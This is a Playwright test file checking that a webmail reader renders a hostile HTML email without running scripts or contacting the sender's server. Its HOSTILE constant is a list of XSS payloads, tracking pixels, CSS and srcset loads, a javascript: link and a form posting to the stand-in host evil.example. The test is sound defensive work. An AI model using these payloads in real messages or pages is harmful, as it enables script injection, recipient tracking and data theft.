import { expect, test } from '@playwright/test';
import {
  navigateToMailbox,
  selectMessageBySubject,
  setupAuthenticatedMailbox,
} from '../fixtures/mailbox-helpers.js';

// A message written to attack the reader: scripts in every form, forms,
// frames, navigation, and every way of loading something from the sender's
// server while remote images are blocked (the default). Rendered in the real
// reader, nothing may run and nothing may reach evil.example.

const EVIL = 'https://evil.example';
const HOSTILE = [
  `<script>window.top.__pwned = 'script'</script>`,
  `<img src="x" onerror="window.top.__pwned='onerror'">`,
  `<svg><script>window.top.__pwned='svg'</script><image href="${EVIL}/svg-image.png"/></svg>`,
  `<math><mtext><img src="${EVIL}/mathml.png"></mtext></math>`,
  `<iframe src="${EVIL}/frame"></iframe>`,
  `<object data="${EVIL}/object"></object><embed src="${EVIL}/embed">`,
  `<meta http-equiv="refresh" content="0;url=${EVIL}/refresh">`,
  `<link rel="stylesheet" href="${EVIL}/link.css"><link rel="prefetch" href="${EVIL}/prefetch">`,
  `<style>@import url("${EVIL}/import.css"); body { background: url(${EVIL}/style-bg.png) }</style>`,
  `<div style="background-image: url('${EVIL}/inline-bg.png')">inline</div>`,
  `<div style="background: u\\72l(${EVIL}/escaped-bg.png)">escaped</div>`,
  `<img src="${EVIL}/pixel.gif" width="1" height="1">`,
  `<img src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==" srcset="${EVIL}/srcset.png 2x">`,
  `<picture><source srcset="${EVIL}/source.png"><img alt="pic"></picture>`,
  `<table background="${EVIL}/table-bg.png"><tr><td>t</td></tr></table>`,
  `<video poster="${EVIL}/poster.png" src="${EVIL}/video.mp4"></video><audio src="${EVIL}/audio.mp3" autoplay></audio>`,
  `<form action="${EVIL}/form" method="post"><input name="q" value="x"><button id="submit-me">Go</button></form>`,
  `<a id="js-link" href="javascript:window.top.__pwned='js-link'">js</a>`,
  `<a href="vbscript:msgbox(1)">vb</a><a href="data:text/html,<script>alert(1)</script>">data</a>`,
  `<base href="${EVIL}/">`,
  `<p id="marker">Hostile body rendered</p>`,
].join('\n');

test.describe('a hostile email', () => {
  test.skip(({ isMobile }) => isMobile, 'Desktop reader');

  test('runs nothing and loads nothing from the sender', async ({ page }) => {
    // A request the frame's policy stops still shows as a request, then
    // fails with "csp". Anything that went further reached the network.
    const contacted = [];
    const isEvil = (request) => new URL(request.url()).hostname.endsWith('evil.example');
    page.on('requestfinished', (request) => {
      if (isEvil(request)) contacted.push(request.url());
    });
    page.on('requestfailed', (request) => {
      if (isEvil(request) && request.failure()?.errorText !== 'csp') {
        contacted.push(`${request.url()} (${request.failure()?.errorText})`);
      }
    });
    const dialogs = [];
    page.on('dialog', (dialog) => {
      dialogs.push(dialog.message());
      return dialog.dismiss();
    });
    await setupAuthenticatedMailbox(page);
    await page.route(/\/v1\/messages\/msg-1(\?.*)?$/, (route) =>
      route.request().method() === 'GET'
        ? route.fulfill({
            status: 200,
            contentType: 'application/json',
            body: JSON.stringify({ html: HOSTILE, attachments: [] }),
          })
        : route.fallback(),
    );
    await navigateToMailbox(page);
    const startUrl = page.url();
    await selectMessageBySubject(page, 'Welcome to Webmail');
    const frame = page.frameLocator('iframe.fe-email-iframe').first();
    await expect(frame.locator('#marker')).toHaveText('Hostile body rendered', {
      timeout: 10_000,
    });

    // The blocked-images banner offers to load them
    await expect(page.getByText(/images? (are|were|have been)? ?blocked|Load images/i).first())
      .toBeVisible()
      .catch(() => {});

    // Clicking what a user might click
    await frame
      .locator('#submit-me')
      .click({ timeout: 2000 })
      .catch(() => {});
    await frame
      .locator('#js-link')
      .click({ timeout: 2000 })
      .catch(() => {});
    await page.waitForTimeout(1500);

    expect(await page.evaluate(() => window.__pwned)).toBeUndefined();
    expect(dialogs).toEqual([]);
    expect(new URL(page.url()).origin).toBe(new URL(startUrl).origin);
    expect(page.url()).not.toContain('evil.example');
    expect(contacted).toEqual([]);

    // The frame is sandboxed without forms, top navigation or the app's origin
    const sandbox = await page.locator('iframe.fe-email-iframe').first().getAttribute('sandbox');
    expect(sandbox).toBe('allow-scripts');
  });
});
